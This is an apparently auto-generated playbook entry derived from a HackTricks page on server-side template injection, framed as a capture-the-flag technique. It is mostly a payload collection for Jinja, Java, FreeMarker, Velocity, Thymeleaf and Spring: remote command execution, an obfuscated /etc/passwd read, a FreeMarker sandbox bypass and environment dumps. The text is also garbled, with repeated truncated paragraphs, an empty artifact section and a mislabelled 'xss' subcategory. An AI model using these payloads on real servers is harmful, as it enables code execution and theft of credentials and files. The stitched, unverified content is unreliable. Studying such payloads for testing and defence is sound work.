# SSTI (Server Side Template Injection)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CAEFAF7F76CB135A`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/ssti-server-side-template-injection/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/ssti-server-side-template-injection/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Server-side template injection is a vulnerability that occurs when an attacker can inject malicious code into a template that is executed on the server. This vulnerability can be found in various technologies, including Jinja. Jinja is a popular template engine used in web applications. Let's consider an example that demonstrates a vulnerable code snippet using Jinja: In this vulnerable code, the name parameter from the user's request is directly passed into the template using the render function. This can potentially allow an attacker to inject malicious code into the name parameter, leading to server-side template injection. For instance, an attacker could craft a request with a payload li

## Concept

Server-side template injection is a vulnerability that occurs when an attacker can inject malicious code into a template that is executed on the server. This vulnerability can be found in various technologies, including Jinja. Jinja is a popular template engine used in web applications. Let's consider an example that demonstrates a vulnerable code snippet using Jinja: In this vulnerable code, the name parameter from the user's request is directly passed into the template using the render function. This can potentially allow an attacker to inject malicious code into the name parameter, leading to server-side template injection. For instance, an attacker could craft a request with a payload li

## Objective

Reproduce the documented solution for SSTI (Server Side Template Injection) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- What is SSTI (Server-Side Template Injection)
- What is SSTI (Server-Side Template Injection) (command 2)
- [TInjA](https://github.com/Hackmanit/TInjA)
- Java

## Tools

burpsuite, curl, netcat, python, strings, file, john

## Phases

### exploitation: What is SSTI (Server-Side Template Injection)

Server-side template injection is a vulnerability that occurs when an attacker can inject malicious code into a template that is executed on the server. This vulnerability can be found in various technologies, including Jinja. Jinja is a popular template engine used in web applications. Let's consider an example that demonstrates a vulnerable code snippet using Jinja: In this vulnerable code, the name parameter from the user's request is directly passed into the template using the render functio

```python
output = template.render(name=request.args.get('name'))
```

### exploitation: What is SSTI (Server-Side Template Injection) (command 2)

Server-side template injection is a vulnerability that occurs when an attacker can inject malicious code into a template that is executed on the server. This vulnerability can be found in various technologies, including Jinja. Jinja is a popular template engine used in web applications. Let's consider an example that demonstrates a vulnerable code snippet using Jinja: In this vulnerable code, the name parameter from the user's request is directly passed into the template using the render functio

Documented artifact:
http://vulnerable-website.com/?name={{bad-stuff-here}}

### analysis: [TInjA](https://github.com/Hackmanit/TInjA)

an efficient SSTI + CSTI scanner which utilizes novel polyglots

```bash
tinja url -u "http://example.com/?name=Kirlia" -H "Authentication: Bearer ey..."
tinja url -u "http://example.com/" -d "username=Kirlia"  -c "PHPSESSID=ABC123..."
```

### analysis: Java

Java - Basic injection Java - Retrieve the system’s environment variables Java - Retrieve /etc/passwd

```java
${7*7}
${{7*7}}
${class.getClassLoader()}
${class.getResource("").getPath()}
${class.getResource("../../../../../index.htm").getContent()}
// if ${...} doesn't work try #{...}, *{...}, @{...} or ~{...}.
```

### analysis: Java (command 2)

Java - Basic injection Java - Retrieve the system’s environment variables Java - Retrieve /etc/passwd

```java
${T(java.lang.System).getenv()}
```

### analysis: Java (command 3)

Java - Basic injection Java - Retrieve the system’s environment variables Java - Retrieve /etc/passwd

```java
${T(java.lang.Runtime).getRuntime().exec('cat etc/passwd')}

${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(T(java.lang.Character).toString(99).concat(T(java.lang.Character).toString(97)).concat(T(java.lang.Character).toString(116)).concat(T(java.lang.Character).toString(32)).concat(T(java.lang.Character).toString(47)).concat(T(java.lang.Character).toString(101)).concat(T(java.lang.Character).toString(116)).concat(T(java.lang.Character).toString(99)).concat(T(java.lang.Character).toString(47)).concat(T(java.lang.Character).toString(112)).concat(T(java.lang.Character).toString(97)).concat(T(java.lang.Character).toString(115)).concat(T(java.lang.Character).toString(115)).concat(T(java.lang.Character).toString(119)).concat(T(java.lang.Character).toString(100))).getInputStream())}
```

### analysis: FreeMarker (Java)

You can try your payloads at https://try.freemarker.apache.org {{7*7}} = {{7*7}} ${7*7} = 49 {7*7} = 49 -- (legacy) ${7*'7'} Nothing ${foobar} Freemarker - Sandbox bypass ⚠️ only works on Freemarker versions below 2.3.30 More information In FreeMarker section of https://portswigger.net/research/server-side-template-injection https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#freemarker

```java
${dwf.newInstance(ec,null)("id")}
```

**Expected:** ${ ex("id")}
[#assign ex = 'freemarker.template.utility.Execute'?new()]${ ex('id')}
${"freemarker.template.utility.Execute"?new()("id")}

${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}

### analysis: Velocity (Java)

More information In Velocity section of https://portswigger.net/research/server-side-template-injection https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection#velocity

```java
// I think this doesn't work
#set($str=$class.inspect("java.lang.String").type)
#set($chr=$class.inspect("java.lang.Character").type)
#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("whoami"))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])
$str.valueOf($chr.toChars($out.read()))
#end

// This should work?
#set($s="")
#set($stringClass=$s.getClass())
#set($runtime=$stringClass.forName("java.lang.Runtime").getRuntime())
#set($process=$runtime.exec("cat%20/flag563378e453.txt"))
#set($out=$process.getInputStream())
#set($null=$process.waitFor() )
#foreach($i+in+[1..$out.available()])
$out.read()
#end
```

### analysis: Thymeleaf

In Thymeleaf, a common test for SSTI vulnerabilities is the expression ${7*7}, which also applies to this template engine. For potential remote code execution, expressions like the following can be used: SpringEL: ${T(java.lang.Runtime).getRuntime().exec('calc')} OGNL: ${#rt = @java.lang.Runtime@getRuntime(),#rt.exec("calc")} Thymeleaf requires these expressions to be placed within specific attributes. However, _expression inlining_ is supported for other template locations, using syntax like [[

```java
#{selection.__${sel.code}__}
```

### analysis: Thymeleaf (command 2)

In Thymeleaf, a common test for SSTI vulnerabilities is the expression ${7*7}, which also applies to this template engine. For potential remote code execution, expressions like the following can be used: SpringEL: ${T(java.lang.Runtime).getRuntime().exec('calc')} OGNL: ${#rt = @java.lang.Runtime@getRuntime(),#rt.exec("calc")} Thymeleaf requires these expressions to be placed within specific attributes. However, _expression inlining_ is supported for other template locations, using syntax like [[

Documented artifact:

### analysis: Thymeleaf (command 3)

In Thymeleaf, a common test for SSTI vulnerabilities is the expression ${7*7}, which also applies to this template engine. For potential remote code execution, expressions like the following can be used: SpringEL: ${T(java.lang.Runtime).getRuntime().exec('calc')} OGNL: ${#rt = @java.lang.Runtime@getRuntime(),#rt.exec("calc")} Thymeleaf requires these expressions to be placed within specific attributes. However, _expression inlining_ is supported for other template locations, using syntax like [[

Documented artifact:
http://localhost:8082/(7*7)
http://localhost:8082/(${T(java.lang.Runtime).getRuntime().exec('calc')})

### analysis: Spring Framework (Java)

Bypass filters Multiple variable expressions can be used, if ${...} doesn't work try #{...}, *{...}, @{...} or ~{...}. Read /etc/passwd Custom Script for payload generation More Information Thymleaf SSTI Payloads all the things

```java
*{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/ssti-server-side-template-injection/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/ssti-server-side-template-injection/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
